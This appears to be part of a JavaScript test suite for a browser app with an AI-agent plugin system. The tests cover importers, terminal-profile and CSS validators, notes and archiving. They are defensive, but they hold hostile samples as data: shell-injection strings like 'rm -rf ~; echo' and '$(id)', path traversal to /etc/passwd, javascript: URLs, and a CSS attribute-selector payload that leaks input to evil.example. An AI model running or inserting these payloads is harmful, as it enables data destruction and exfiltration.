  const h = I.chromiumHistory([{ url: "https://a.com/", title: "A", last_visit_time: (NOW + 11644473600000 - 1000) * 1000 }, { url: "javascript:1", title: "x", last_visit_time: 1 }, { url: "https://b.com/", title: "B", last_visit_time: 0 }, { url: "https://a.com/", title: "dup", last_visit_time: (NOW + 11644473600000 - 2000) * 1000 }], NOW);
  assert.deepEqual(h.map(x => x.url), ["https://a.com/"]);                                                          // without a valid date and javascript: left out; repeated only once
});
test("import: Firefox (folders, tags left out) and history", () => {
  const G = (id, parent, guid, title, type = 2, url, add) => ({ id, parent, guid, title, type, url, dateAdded: add });
  const t = Date.UTC(2024, 5, 1) * 1000;
  const lines = [ G(1, 0, "root________", ""), G(2, 1, "menu________", "menu"), G(3, 1, "toolbar_____", "toolbar"), G(4, 1, "tags________", ""), G(5, 1, "unfiled_____", "unfiled"),
    G(10, 3, "pastaTrab___", "Work"), G(11, 10, "x", "Doc", 1, "https://doc.com/", t), G(12, 3, "y", "Bar", 1, "https://bar.com/", t), G(13, 5, "z", "Loose", 1, "https://loose.com/", t),
    G(20, 4, "tagfolder___", "my-tag"), G(21, 20, "w", "Repeated by the tag", 1, "https://doc.com/", t), G(22, 3, "v", "Bad", 1, "javascript:1", t), G(23, 3, "u", "sep", 3) ];
  const r = I.firefoxBookmarks(lines, NOW);
  assert.deepEqual(r.map(x => x.url).sort(), ["https://bar.com/", "https://doc.com/", "https://loose.com/"]);       // tag does not repeat, javascript: and separator left out
  assert.equal(r.find(x => x.url === "https://doc.com/").folder, "Bookmarks bar / Work"); assert.equal(r.find(x => x.url === "https://loose.com/").folder, "Other bookmarks");
  const cycle = [G(1, 2, "a", "a"), G(2, 1, "b", "b"), G(3, 1, "c", "c", 1, "https://c.com/", t)];
  assert.equal(I.firefoxBookmarks(cycle, NOW).length, 1);                                                          // parent in a cycle: does not hang
  assert.deepEqual(I.firefoxHistory([{ url: "https://a.com/", title: "A", last_visit_date: Date.UTC(2025, 1, 1) * 1000 }, { url: "file:///x", title: "", last_visit_date: Date.UTC(2025, 1, 1) * 1000 }, { url: "https://never.com/", title: "", last_visit_date: null }], NOW).map(x => x.url), ["https://a.com/"]);
});
test("import: tolerant Arc (Markdown and JSON), without depending on the structure", () => {
  const md = "# Work\n\n## Favorites\n- [Docs](https://docs.com/a)\n- [Bad](javascript:alert(1))\n\n## Pinned\n  - Folder\n    - [Repo](https://git.com/x) and [Other](https://o.com/)\n- https://loose.com/p).\n# Personal\n- [Dup](https://docs.com/a)\n";
  const r = I.arcMarkdown(md);
  assert.deepEqual(r.map(x => x.url), ["https://docs.com/a", "https://git.com/x", "https://o.com/", "https://loose.com/p"]);
  assert.deepEqual(r.map(x => x.folder), ["Favorites", "Pinned", "Pinned", "Pinned"]);
  assert.deepEqual(I.arcMarkdown(""), []); assert.deepEqual(I.arcMarkdown(null), []);
  const json = { sidebar: { containers: [{}, { items: ["id1", { id: "id1", data: { tab: { savedURL: "https://a.com/", savedTitle: "A" } } }, "id2", { data: { tab: { savedURL: "javascript:1", savedTitle: "x" } } }, "id3", { data: { list: {} } }, "id4", { data: { tab: { savedURL: "https://a.com/", savedTitle: "dup" } } }] }] } };
  assert.deepEqual(I.arcJson(json, NOW).map(x => x.url), ["https://a.com/"]);                                       // finds it wherever it is; javascript: and repeats left out
  assert.deepEqual(I.arcJson(null), []); assert.deepEqual(I.arcJson("text"), []); assert.deepEqual(I.arcJson([]), []);
  const background = {}; let p = background; for (let i = 0; i < 200; i++) { p.x = {}; p = p.x; } p.savedURL = "https://background.com/";
  assert.deepEqual(I.arcJson(background, NOW), []);                                                                      // absurd nesting: stopped, without blowing the stack
});
test("import: Arc preview names what is not migrated and leaves the export unchanged", t => {
  const fs = require("node:fs"), os = require("node:os"), path = require("node:path");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-arc-test-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, "Arc Data Export.md");
  const exported = "# Work\n## Favorites\n- [Docs](https://docs.test/?token=synthetic)\n";
  fs.writeFileSync(file, exported);
  const preview = require("../src/main/importhost.js")({ TEST_MODE: true }).readIt({ file });
  assert.equal(preview.bookmarks.n, 1);
  assert.match(preview.warnings.join(" "), /spaces, tab order, pinning, preferences, history, passwords, and signed-in sessions/i);
  assert.doesNotMatch(JSON.stringify(preview), /token=synthetic/);
  assert.equal(fs.readFileSync(file, "utf8"), exported);
});
test("import: merging never deletes or alters what already exists, and importing twice does not duplicate", () => {
  const already = [{ url: "https://a.com/", title: "My title", t: 5 }, { url: "https://b.com/", title: "B", t: 1 }];
  const r = I.mergeBookmarks(already, [{ url: "https://a.com/", title: "other", t: 99 }, { url: "https://new1.com/", title: "n1", t: 10 }, { url: "https://new2.com/", title: "n2", t: 20 }]);
  assert.deepEqual(r.list.map(x => x.url), ["https://a.com/", "https://b.com/", "https://new2.com/", "https://new1.com/"]);   // yours first, intact; new ones by date
  assert.equal(r.list[0].title, "My title"); assert.equal(r.added, 2);
  assert.equal(I.mergeBookmarks(r.list, [{ url: "https://new1.com/", title: "n1", t: 10 }]).added, 0);                  // second time: nothing new
  const full = I.mergeBookmarks(already, [{ url: "https://x.com/", title: "", t: 1 }, { url: "https://y.com/", title: "", t: 2 }], 3);
  assert.equal(full.list.length, 3); assert.deepEqual(full.list.slice(0, 2).map(x => x.url), ["https://a.com/", "https://b.com/"]); assert.equal(full.droppedByLimit, 1);   // the limit cuts the imported, never yours
  const mapObj = new Map([["https://a.com/", { url: "https://a.com/", title: "", t: 100 }]]);
  const h = I.mergeHistory(mapObj, [{ url: "https://a.com/", title: "A", t: 50 }, { url: "https://a.com/", title: "A2", t: 200 }, { url: "https://b.com/", title: "B", t: 7 }]);
  assert.deepEqual(h, { added: 1, updated: 1 }); assert.equal(mapObj.get("https://a.com/").t, 200); assert.equal(mapObj.get("https://a.com/").title, "A2");
  assert.deepEqual(I.sample([{ url: "https://www.example.com/secret?token=1", title: "Panel" }, { url: "https://b.com/x", title: "" }]), ["Panel (example.com)", "b.com"]);   // the sample never shows the whole URL
});

const S = require("../src/main/seals.js");
test("seals: only what was sealed with the key counts, and any change invalidates", () => {
  const k = S.newKey(), k2 = S.newKey(), obj = { version: 1, plugins: { "a-b": { hash: "x", approvedPermissions: ["commands"], enabled: true } } };
  assert.ok(S.keyOk(k) && !S.keyOk("curta") && !S.keyOk(null)); assert.notEqual(k, k2);
  const sealValue = S.seal(k, obj);
  assert.ok(S.verify(k, obj, sealValue));
  assert.equal(S.seal(k, { plugins: obj.plugins, version: 1 }), sealValue);                                    // order of the keys does not matter
  assert.ok(!S.verify(k2, obj, sealValue));                                                                  // another key (the agent does not have it)
  const forged = JSON.parse(JSON.stringify(obj)); forged.plugins["a-b"].approvedPermissions.push("tabs.control");
  assert.ok(!S.verify(k, forged, sealValue));                                                               // permission added
  const forged2 = JSON.parse(JSON.stringify(obj)); forged2.plugins["a-b"].hash = "recalculated-by-the-agent";
  assert.ok(!S.verify(k, forged2, sealValue));                                                              // hash recalculated
  for (const bad of [undefined, null, "", "abc", sealValue.slice(1), sealValue + "0", 5, {}]) assert.ok(!S.verify(k, obj, bad), String(bad));
  assert.ok(!S.verify("naochave", obj, sealValue));
  assert.equal(S.canonical({ b: 1, a: [2, { d: 1, c: 2 }] }), '{"a":[2,{"c":2,"d":1}],"b":1}');
});

const AG = require("../src/main/agent.js");
test("agent: the request is validated before going anywhere", () => {
  assert.equal(AG.validateRequest("  makes the background darker  ").request, "makes the background darker");
  assert.equal(AG.validateRequest("line 1\r\nline 2").request, "line 1\nline 2");                                   // line break counts
  for (const bad of ["", "   ", null, undefined, 5, {}, "a".repeat(AG.MAX_REQUEST + 1), "has\u0000null", "has\u0007bell", "esc\u001b[31m"]) assert.ok(AG.validateRequest(bad).error, String(bad).slice(0, 20));
});
test("agent: the prompt carries the request as data and the rules that protect the user", () => {
  const p = AG.buildPrompt("I want the light theme");
  assert.ok(p.includes('"""\nI want the light theme\n"""') && p.includes("AGENTS.md") && p.includes("my-plugins/<id>/") && p.includes("plugins.lock.json") && /Do NOT try to install/.test(p) && /never say you installed/.test(p) && /say so clearly/.test(p));
});
test("agent: the Claude Code command only reads and edits files, no shell, no saved session", () => {
  const a = AG.argvClaude();
  assert.equal(a[a.indexOf("--tools") + 1], "Read,Edit,Write,Glob,Grep");
  assert.ok(!a.join(" ").includes("Bash") && !a.includes("--dangerously-skip-permissions") && !a.includes("bypassPermissions"));   // never the dangerous mode
  assert.equal(a[a.indexOf("--permission-mode") + 1], "acceptEdits"); assert.ok(a.includes("--no-session-persistence") && a.includes("--setting-sources") && a.includes("-p"));
  assert.ok(!a.some(x => x.includes("quero")) && AG.visibleCommand("/usr/bin/claude").startsWith("/usr/bin/claude -p "));       // the request never becomes an argument
});
test("agent: snapshot diff, new plugins and the layer the agent can touch", () => {
  const before = { "style.css": "1", "settings.json": "2", "plugins/x/a.js": "3" }, after = { "style.css": "9", "settings.json": "2", "my-plugins/new-one/plugin.json": "4", "my-plugins/new-one/style.css": "5", "my-plugins/Bad/plugin.json": "6" };
  const d = AG.diffSnapshots(before, after);
  assert.deepEqual(d, { added: ["my-plugins/Bad/plugin.json", "my-plugins/new-one/plugin.json", "my-plugins/new-one/style.css"], removedList: ["plugins/x/a.js"], changed: ["style.css"] });
  assert.ok(AG.onChanged(d) && !AG.onChanged(AG.diffSnapshots(before, before)));
  assert.deepEqual(AG.newPlugins(d), ["new-one"]);                                                                           // invalid id (uppercase) does not count
  for (const forbidden of ["plugins.lock.json", "AGENTS.md", "CLAUDE.md", "schema", "reference"]) assert.ok(!AG.USER_LAYER.includes(forbidden), forbidden);
  assert.equal(AG.safeRel("/a/b", "/a/b/c/d.txt"), "c/d.txt"); assert.equal(AG.safeRel("/a/b", "/a/x"), null); assert.equal(AG.safeRel("/a/b", "/a/b"), null);
});

const TM = require("../src/main/terminals.js");
test("terminals: the installed Copilot CLI is offered and launched as an approved Windows executable", () => {
  const prefix = String.raw`C:\Test User (QA)\npm`;
  const exe = prefix + "\\copilot.exe";
  const shim = prefix + "\\copilot.cmd";
  const pack = prefix + "\\node_modules\\@github\\copilot-win32-x64\\copilot.exe";
  const nested = prefix + "\\node_modules\\@github\\copilot\\node_modules\\@github\\copilot-win32-x64\\copilot.exe";
  const files = new Set([shim, pack, "copilot.exe", "relative\\copilot.exe"]);
  const resolve = name => TM.resolveWindowsProgram(name, { arch: "x64", env: { Path: `.;relative;"${prefix}"` }, exists: file => files.has(file) });
  assert.equal(resolve("copilot"), pack);
  files.add(nested);
  assert.equal(resolve("copilot"), nested);
  files.add(exe);
  assert.equal(resolve("copilot"), exe);
  assert.equal(resolve("copilot.exe"), exe);
  assert.equal(resolve(exe), exe);
  assert.equal(TM.resolveWindowsProgram("copilot", { fullPathOnly: true, arch: "x64", env: { PATH: prefix }, exists: file => files.has(file) }), null);
  assert.equal(resolve("copilot.cmd"), null);
  assert.equal(resolve(shim), null);
  assert.equal(resolve("missing"), null);
  files.delete(exe);
  files.delete(shim);
  assert.equal(resolve("copilot"), null);
  const profile = TM.builtins({ shell: "cmd.exe", hasCopilot: true }).find(p => p.command === "copilot");
  assert.equal(profile.name, "GitHub Copilot CLI");
  assert.deepEqual(TM.howToStart({ platform: "win32", program: pack, args: profile.args }), { file: pack, args: [] });
  assert.ok(!TM.builtins({ shell: "cmd.exe" }).some(p => p.command === "copilot"));
});
test("terminals: valid proposal and normalized; the command is a PROGRAM, never a shell line", () => {
  assert.deepEqual(TM.validateProposal({ name: " Claude ", command: "claude", args: ["--resume"] }).profile, { name: "Claude", command: "claude", args: ["--resume"], cwd: "~" });
  assert.ok(TM.validateProposal({ name: "x", command: "/usr/local/bin/my-program", cwd: "/tmp" }).profile && TM.validateProposal({ name: "w", command: "C:\\Program Files\\App\\app.exe", cwd: "C:\\Users" }).profile);
  const refuse = p => assert.ok(TM.validateProposal(p).error, JSON.stringify(p).slice(0, 70));
  for (const c of ["rm -rf ~; echo", "sh -c 'id'", "claude && ls", "claude | tee x", "$(id)", "`id`", "a>b", "a<b", "a\nb", "claude\u0000", "", "   ", "x".repeat(301), "a*", "a?b", "a#b"]) refuse({ name: "n", command: c });
  for (const n of ["", "  ", "a".repeat(41), "has\u0007bell", 5, null]) refuse({ name: n, command: "claude" });
  refuse({ name: "n", command: "claude", args: "--x" }); refuse({ name: "n", command: "claude", args: ["a", 5] }); refuse({ name: "n", command: "claude", args: Array(41).fill("a") }); refuse({ name: "n", command: "claude", args: ["a\nb"] });
  for (const cwd of ["relative/folder", "../x", "", 5, "x".repeat(301), "~\u0000"]) refuse({ name: "n", command: "claude", cwd });
  refuse(null); refuse([]); refuse("claude");
  assert.deepEqual(TM.validateProposal({ name: "n", command: "claude", args: ["--dir", "a folder with space", "'quotes'", "$HOME"] }).profile.args, ["--dir", "a folder with space", "'quotes'", "$HOME"]);   // an argument can have whatever it wants: it never goes through a shell
});
test("terminals: terminals.json (list or object) only hands over the valid ones, with no repeated name and at most 20", () => {
  const r = TM.cleanProposals({ terminals: [{ name: "A", command: "claude" }, { name: "a", command: "other" }, { name: "Bad", command: "rm -rf /; x" }, null, { name: "B", command: "codex", args: ["--x"] }] });
  assert.deepEqual(r.valid.map(p => p.name), ["A", "B"]); assert.equal(r.refused.length, 3); assert.ok(r.refused.some(x => /repeated/.test(x.reason)) && r.refused.some(x => /shell/.test(x.reason)));
  assert.deepEqual(TM.cleanProposals([{ name: "L", command: "x" }]).valid.length, 1);
  assert.equal(TM.cleanProposals(Array.from({ length: 50 }, (_, i) => ({ name: "n" + i, command: "x" }))).valid.length, TM.MAX_PROFILES);
  assert.deepEqual(TM.cleanProposals("text").valid, []); assert.ok(TM.cleanProposals("text").refused.length === 1); assert.deepEqual(TM.cleanProposals(undefined), { valid: [], refused: [] });
});
test("terminals: the approval only holds for the EXACT command (changing any part asks to approve again)", () => {
  const p = { name: "Claude", command: "claude", args: ["--a"], cwd: "~" }, approvedEntries = [{ id: "i", name: "Claude", proposed: { command: "claude", args: ["--a"], cwd: "~" }, command: "/usr/bin/claude", args: ["--a"], cwd: "~" }];
  assert.equal(TM.proposalState(approvedEntries, p).state, "approved");
  for (const change of [{ command: "other" }, { args: ["--a", "--dangerous"] }, { args: [] }, { cwd: "/" }]) assert.equal(TM.proposalState(approvedEntries, { ...p, ...change }).state, "changed", JSON.stringify(change));
  assert.equal(TM.proposalState(approvedEntries, { ...p, name: "Other" }).state, "new");
  assert.equal(TM.idOf({ command: "a", args: ["x"], cwd: "~" }), TM.idOf({ cwd: "~", args: ["x"], command: "a" }));                    // order of the keys does not matter
  assert.notEqual(TM.idOf({ command: "a", args: ["x"], cwd: "~" }), TM.idOf({ command: "a", args: ["y"], cwd: "~" }));
});
test("terminals: the command is started WITHOUT a shell interpreting (program and arguments become argv)", () => {
  const u = TM.howToStart({ platform: "darwin", shell: "/bin/zsh", program: "/usr/bin/claude", args: ["--x", "a b; rm -rf ~", "$(id)"] });
  assert.equal(u.file, "/bin/zsh"); assert.deepEqual(u.args.slice(0, 4), ["-l", "-i", "-c", 'exec "$0" "$@"']);
  assert.deepEqual(u.args.slice(4), ["/usr/bin/claude", "--x", "a b; rm -rf ~", "$(id)"]);                                              // the dangerous text is DATA (argv), not code
  assert.ok(!u.args[3].includes("rm") && !u.args[3].includes("claude"));                                                                // the only shell text is fixed
  assert.deepEqual(TM.howToStart({ platform: "linux", shell: "/bin/bash", program: "/bin/bash", args: [], isShell: true }), { file: "/bin/bash", args: ["-l"] });
  assert.deepEqual(TM.howToStart({ platform: "win32", shell: "cmd.exe", program: "C:\\x\\a.exe", args: ["/k"] }), { file: "C:\\x\\a.exe", args: ["/k"] });
  assert.equal(TM.expandCwd("~", "/h"), "/h"); assert.equal(TM.expandCwd("~/p", "/h"), path.join("/h", "p")); assert.equal(TM.expandCwd("/abs", "/h"), "/abs");
  assert.equal(TM.systemShell({ platform: "darwin", env: { SHELL: "/bin/fish" }, exists: () => true }), "/bin/fish"); assert.equal(TM.systemShell({ platform: "darwin", env: { SHELL: "relative" }, exists: () => true }), "/bin/zsh");
  assert.equal(TM.systemShell({ platform: "linux", env: {}, exists: () => false }), "/bin/bash"); assert.equal(TM.systemShell({ platform: "win32", env: { ComSpec: "C:\\W\\cmd.exe" }, exists: () => true }), "C:\\W\\cmd.exe");
  assert.deepEqual(TM.builtins({ shell: "/bin/zsh", hasClaude: false }).map(p => p.name), ["System shell"]); assert.deepEqual(TM.builtins({ shell: "/bin/zsh", hasClaude: true }).map(p => p.name), ["System shell", "Claude Code"]);
});

const BO = require("../src/main/boosts.js");
const b0 = { name: "Reading", sites: ["Example.com", "*.wikipedia.org"], css: "body { max-width: 70ch; margin: auto; } /* ok */ a { color: #06c }" };
test("boosts: valid proposal and normalized (sites lowercase, no repeats)", () => {
  assert.deepEqual(BO.validateProposal({ ...b0, name: " Reading ", sites: ["Example.com", "example.com"] }).boost, { name: "Reading", sites: ["example.com"], css: b0.css });
  assert.deepEqual(BO.validateProposal({ ...b0, sites: ["localhost", "127.0.0.1"] }).boost.sites, ["localhost", "127.0.0.1"]);
  assert.ok(BO.validateProposal({ name: "i", sites: ["a.b.co.uk"], css: "p{background:url(data:image/png;base64,AAA)}" }).boost);
});
test("boosts: only visual and local CSS; everything that reads data, loads from outside or runs code is refused", () => {
  const bad = css => assert.ok(BO.validateProposal({ ...b0, css }).error, String(css).slice(0, 60));
  for (const css of ["@import 'https://x.com/a.css';", "@IMPORT url(x)", 'input[value^="a"] { background: url(https://evil.example/a) }', "a{background:url( 'http://e/x' )}", "a{background:URL(//e/x)}", "a{background:u\\72l(http://e/x)}",
    "a{background:image-set('http://e/x' 1x)}", "@font-face{font-family:x;src:local(y)}", "a{width:expression(alert(1))}", "a{behavior:url(x.htc)}", "a{-moz-binding:x}", "a{background:url(javascript:alert(1))}",
    "</style><script>alert(1)</script>", "a{}<!--", "a{ x: \u0000 }", "", "   ", "x".repeat(BO.MAX_CSS + 1), 5, null]) bad(css);
  bad("/* hides */ @import/**/'https://e/a.css';");        // a comment in the middle does not hide the word
});
test("boosts: name and sites validated (no scheme, port, path, loose wildcard)", () => {
  const bad = p => assert.ok(BO.validateProposal({ ...b0, ...p }).error, JSON.stringify(p).slice(0, 70));
  for (const n of ["", "  ", "a".repeat(41), "a\nb", 5]) bad({ name: n });
  for (const s of ["https://example.com", "example.com/x", "example.com:8080", "*", "*.com", "com", "*example.com", "exa mple.com", "-a.com", "a..com", "*.localhost", "*.127.0.0.1", "1.2.3", "[::1]", "", 5]) bad({ sites: [s] });
  bad({ sites: [] }); bad({ sites: "example.com" }); bad({ sites: Array.from({ length: 11 }, (_, i) => `s${i}.com`) });
  assert.ok(BO.validateProposal(null).error && BO.validateProposal([]).error && BO.validateProposal("x").error);
});
test("boosts: boosts.json (list or object) only hands over the valid ones, with no repeated name and at most 30", () => {
  const r = BO.cleanProposals({ boosts: [b0, { ...b0, name: "reading" }, { ...b0, name: "Bad", css: "@import 'x';" }, null, { ...b0, name: "Other" }] });
  assert.deepEqual(r.valid.map(b => b.name), ["Reading", "Other"]); assert.equal(r.refused.length, 3);
  assert.equal(BO.cleanProposals([b0]).valid.length, 1); assert.deepEqual(BO.cleanProposals(undefined), { valid: [], refused: [] }); assert.equal(BO.cleanProposals("text").refused.length, 1);
  assert.equal(BO.cleanProposals(Array.from({ length: 60 }, (_, i) => ({ ...b0, name: "n" + i }))).valid.length, BO.MAX_BOOSTS);
});
test("boosts: the site matches by exact host or *.domain, only on http(s)", () => {
  assert.ok(BO.matchSite("example.com", "EXAMPLE.com") && !BO.matchSite("example.com", "www.example.com") && !BO.matchSite("example.com", "example.com.evil.io") && !BO.matchSite("example.com", "myexample.com"));
  assert.ok(BO.matchSite("*.example.com", "www.example.com") && BO.matchSite("*.example.com", "a.b.example.com") && !BO.matchSite("*.example.com", "example.com") && !BO.matchSite("*.example.com", "xexample.com") && !BO.matchSite("*.example.com", "example.com.evil.io"));
  const approvedEntries = [{ name: "A", id: "i", sites: ["example.com"], css: "a{}" }, { name: "B", id: "j", sites: ["*.example.com", "other.org"], css: "b{}" }];
  assert.equal(BO.cssForUrl(approvedEntries, "https://example.com/p?q=1"), "a{}"); assert.equal(BO.cssForUrl(approvedEntries, "http://www.example.com/"), "b{}"); assert.equal(BO.cssForUrl(approvedEntries, "https://x.other.org/") , "");
  assert.equal(BO.cssForUrl(approvedEntries, "https://other.org/"), "b{}"); assert.equal(BO.cssForUrl(approvedEntries, "file:///etc/hosts"), ""); assert.equal(BO.cssForUrl(approvedEntries, "about:blank"), ""); assert.equal(BO.cssForUrl(approvedEntries, "terminal:Claude"), ""); assert.equal(BO.cssForUrl(approvedEntries, "junk"), "");
  assert.equal(BO.cssForUrl(approvedEntries, "https://evil.io/example.com"), "");  assert.equal(BO.cssForUrl(approvedEntries, "https://example.com@evil.io/"), "");
});
test("boosts: the approval only holds for the EXACT CSS and sites (changing any part asks to approve again)", () => {
  const p = BO.validateProposal(b0).boost, approvedEntries = [{ name: p.name, id: BO.idOf(p), sites: p.sites, css: p.css }];
  assert.equal(BO.proposalState(approvedEntries, p).state, "approved");
  assert.equal(BO.proposalState(approvedEntries, { ...p, css: p.css + " " }).state, "changed"); assert.equal(BO.proposalState(approvedEntries, { ...p, sites: [...p.sites, "bank.com"] }).state, "changed"); assert.equal(BO.proposalState(approvedEntries, { ...p, name: "Other" }).state, "new");
  assert.equal(BO.idOf({ sites: ["a.com"], css: "x" }), BO.idOf({ css: "x", sites: ["a.com"] })); assert.notEqual(BO.idOf({ sites: ["a.com"], css: "x" }), BO.idOf({ sites: ["b.com"], css: "x" }));
});

const ARCHIVE_RULES = require("../src/main/archive.js");
test("archive: only loose tabs, page tabs, http(s) and idle for a while (never the active, pinned, terminal, split, loading, failed, with sound)", () => {
  const H = 3600000, now = 100 * H, base = { pinned: false, loading: false, url: "https://a.com/", lastUsed: now - 30 * H };
  const tabs = [{ ...base, id: 1 }, { ...base, id: 2, pinned: true }, { ...base, id: 3, kind: "terminal", url: "terminal:x" }, { ...base, id: 4 }, { ...base, id: 5 }, { ...base, id: 6, loading: true }, { ...base, id: 7, lastUsed: now - 2 * H },
    { ...base, id: 8, url: "about:blank" }, { ...base, id: 9, url: "file:///etc/passwd" }, { ...base, id: 10 }, { ...base, id: 11, kind: "page" },
    { ...base, id: 12, kind: "page", failure: { kind: "load", url: "https://a.com/retry" } }];
  const r = ARCHIVE_RULES.chooseToArchive(tabs, { now, hours: 24, active: 4, splitView: [5], playing: a => a.id === 10 }).map(a => a.id);
  assert.deepEqual(r, [1, 11]);
  assert.deepEqual(ARCHIVE_RULES.chooseToArchive(tabs, { now, hours: 0, active: 4 }), []); assert.deepEqual(ARCHIVE_RULES.chooseToArchive(tabs, { now, hours: -1, active: 4 }), []); assert.deepEqual(ARCHIVE_RULES.chooseToArchive(tabs, { now, hours: NaN, active: 4 }), []);
  assert.deepEqual(ARCHIVE_RULES.chooseToArchive(tabs, { now, hours: 24 * 365, active: 4 }), []);
});
test("archive: what comes from disk is data: only http(s), clean title, at most 500", () => {
  const r = ARCHIVE_RULES.cleanArchive({ tabs: [{ url: "https://a.com/", title: "A\u0007\nB", at: 5 }, { url: "javascript:alert(1)", title: "x", at: 1 }, { url: "file:///etc/passwd", title: "x", at: 1 }, { url: "https://b.com/", title: 7, at: 2 }, { url: 5, at: 1 }, null, { url: "https://c.com/", title: "no date" }, { url: "https://d.com/", title: "t".repeat(500), at: 3 }] });
  assert.deepEqual(r.map(x => x.url), ["https://a.com/", "https://b.com/", "https://d.com/"]); assert.equal(r[0].title, "A  B"); assert.equal(r[1].title, "7"); assert.equal(r[2].title.length, 200);
  assert.deepEqual(ARCHIVE_RULES.cleanArchive(null), []); assert.deepEqual(ARCHIVE_RULES.cleanArchive({ tabs: "x" }), []); assert.equal(ARCHIVE_RULES.cleanArchive({ tabs: Array.from({ length: 900 }, (_, i) => ({ url: `https://s${i}.com/`, at: i })) }).length, ARCHIVE_RULES.MAX_ARCHIVE);
});
test("archive: appending puts the newest in front, without repeating an address and with a limit", () => {
  const r = ARCHIVE_RULES.append([{ url: "https://a.com/", title: "velha", at: 1 }, { url: "https://b.com/", title: "b", at: 2 }], [{ url: "https://a.com/", title: "new", at: 9 }, { url: "https://c.com/", title: "", at: 8 }]);
  assert.deepEqual(r.map(x => [x.url, x.title]), [["https://a.com/", "new"], ["https://c.com/", "https://c.com/"], ["https://b.com/", "b"]]);
  assert.equal(ARCHIVE_RULES.append(Array.from({ length: 500 }, (_, i) => ({ url: `https://s${i}.com/`, title: "t", at: i })), [{ url: "https://new.com/", title: "n", at: 1 }]).length, 500);
});

const NT = require("../src/main/notes.js");
test("notes: only names the browser itself generates (no path, .. or different extension)", () => {
  for (const n of ["20261202-101530.md", "20261202-101530-good-idea.md", "20261202-101530-a-2.md"]) assert.ok(NT.isValidName(n), n);
  for (const n of ["../x.md", "../../etc/passwd", "20261202-101530.md/../../x", "a/20261202-101530.md", "20261202-101530.txt", "20261202-101530.md\u0000", "x.md", "", ".removed", "20261202-101530-A.md", "20261202-101530--a.md", "20261202-101530-a-.md", 5, null, "20261202-101530-" + "a".repeat(200) + ".md"]) assert.ok(!NT.isValidName(n), String(n));
});
test("notes: name from the text (no accent, no symbol, no repeats)", () => {
  const t = new Date(2026, 11, 2, 9, 5, 7).getTime();
  assert.equal(NT.fileName("Idea: sugar & coffee!", t), "20261202-090507-idea-sugar-coffee.md"); assert.equal(NT.fileName("???", t), "20261202-090507.md");
  assert.equal(NT.fileName("x", t, n => n === "20261202-090507-x.md"), "20261202-090507-x-2.md"); assert.ok(NT.isValidName(NT.fileName("../../etc/passwd; rm -rf ~", t)));
  assert.ok(NT.fileName("a".repeat(500), t).length < 80 && NT.isValidName(NT.fileName("a".repeat(500), t)));
});
test("notes: text cleaned and limited; title; page only http(s)", () => {
  assert.equal(NT.cleanText("a\u0007b\r\nc\u0000"), "ab\nc"); assert.equal(NT.cleanText(5), ""); assert.equal(NT.cleanText("x".repeat(NT.MAX_TEXT + 50)).length, NT.MAX_TEXT);
  assert.equal(NT.titleOf("\n\n## My title\nbody"), "My title"); assert.equal(NT.titleOf(""), "(no text)"); assert.equal(NT.titleOf("t".repeat(300)).length, 80);
  assert.equal(NT.buildNote("   ", null), ""); assert.equal(NT.buildNote("hi", null), "hi");
  assert.equal(NT.buildNote("hi", { url: "https://a.com/x", title: "A\nB" }), "hi\n\n---\nPage: A B\nhttps://a.com/x");
  for (const url of ["javascript:alert(1)", "file:///etc/passwd", "about:blank", 5, undefined]) assert.equal(NT.buildNote("hi", { url, title: "t" }), "hi", String(url));
  const ns = [{ title: "Shopping", text: "milk and bread" }, { title: "Idea", text: "a browser" }];
  assert.deepEqual(NT.search(ns, "BREAD").map(n => n.title), ["Shopping"]); assert.equal(NT.search(ns, "").length, 2); assert.equal(NT.search(ns, "zzz").length, 0);
});

test("plugins: panels (the plugin's own .html pages) require the permission and a safe path", () => {
  const base = { api: 0, id: "my-panel", name: "Panel", version: "1.0.0", permissions: ["panels"], panels: [{ id: "notes", title: "My notes", file: "panel/index.html" }] };
  const ok = P.validateManifest(base); assert.ok(ok.manifest && !ok.warnings.some(a => /panels/.test(a)), JSON.stringify(ok)); assert.deepEqual(ok.manifest.panels, base.panels);
  assert.ok(P.validateManifest({ ...base, permissions: [] }).error, "without the permission");
  for (const file of ["../x.html", "/etc/x.html", "a\\b.html", "x.js", "x", "a/../b.html", ".git/x.html", "a b.html", ""]) assert.ok(P.validateManifest({ ...base, panels: [{ id: "a", title: "t", file }] }).error, file);
  for (const p of [{ id: "A", title: "t", file: "a.html" }, { id: "a", title: "", file: "a.html" }, { id: "a", file: "a.html" }, null]) assert.ok(P.validateManifest({ ...base, panels: [p] }).error, JSON.stringify(p));
  assert.ok(P.validateManifest({ ...base, panels: [base.panels[0], base.panels[0]] }).error, "repeated id"); assert.ok(P.validateManifest({ ...base, panels: Array.from({ length: 6 }, (_, i) => ({ id: "p" + i, title: "t", file: "a.html" })) }).error, "more than 5");
  assert.ok(P.validateManifest({ ...base, panels: "x" }).error);
  assert.ok(P.validateManifest({ ...base, panels: undefined }).manifest.warnings === undefined && P.validateManifest({ ...base, panels: undefined }).warnings.some(a => /asks for "panels"/.test(a)));
});

const I18N = require("../src/main/i18n.js");
test("i18n: a text is its own key; placeholders are filled in order; unknown keys fall back to English", () => {
  I18N.setLanguage("en"); assert.equal(I18N.tr("Close"), "Close"); assert.equal(I18N.tr("{0} tabs in {1}", 3, "Work"), "3 tabs in Work");
  I18N.setLanguage("pt-BR"); assert.equal(I18N.tr("Cancel"), "Cancelar"); assert.equal(I18N.tr("Nobody translated this"), "Nobody translated this");
  assert.equal(I18N.tr("Search or type an address"), "Pesquise ou digite um endereço"); assert.equal(I18N.tr("Space {0}", 2), "Espaço 2");
  assert.equal(I18N.withLanguage("en", () => I18N.tr("Cancel")), "Cancel"); assert.equal(I18N.tr("Cancel"), "Cancelar");   // withLanguage goes back
  I18N.setLanguage("klingon"); assert.equal(I18N.language, "en");
});
test("i18n: auto follows the system language, anything without a translation is English", () => {
  assert.equal(I18N.resolveLanguage("auto", "pt-BR"), "pt-BR"); assert.equal(I18N.resolveLanguage("auto", "pt_PT"), "pt-BR"); assert.equal(I18N.resolveLanguage("auto", "en-US"), "en");
  assert.equal(I18N.resolveLanguage("auto", "de"), "en"); assert.equal(I18N.resolveLanguage("en", "pt-BR"), "en"); assert.equal(I18N.resolveLanguage("pt-BR", "en-US"), "pt-BR"); assert.equal(I18N.resolveLanguage(undefined, undefined), "en");
});
test("i18n: the pt-BR catalog only has real texts: no empty value and every {n} placeholder of the key is in the translation", () => {
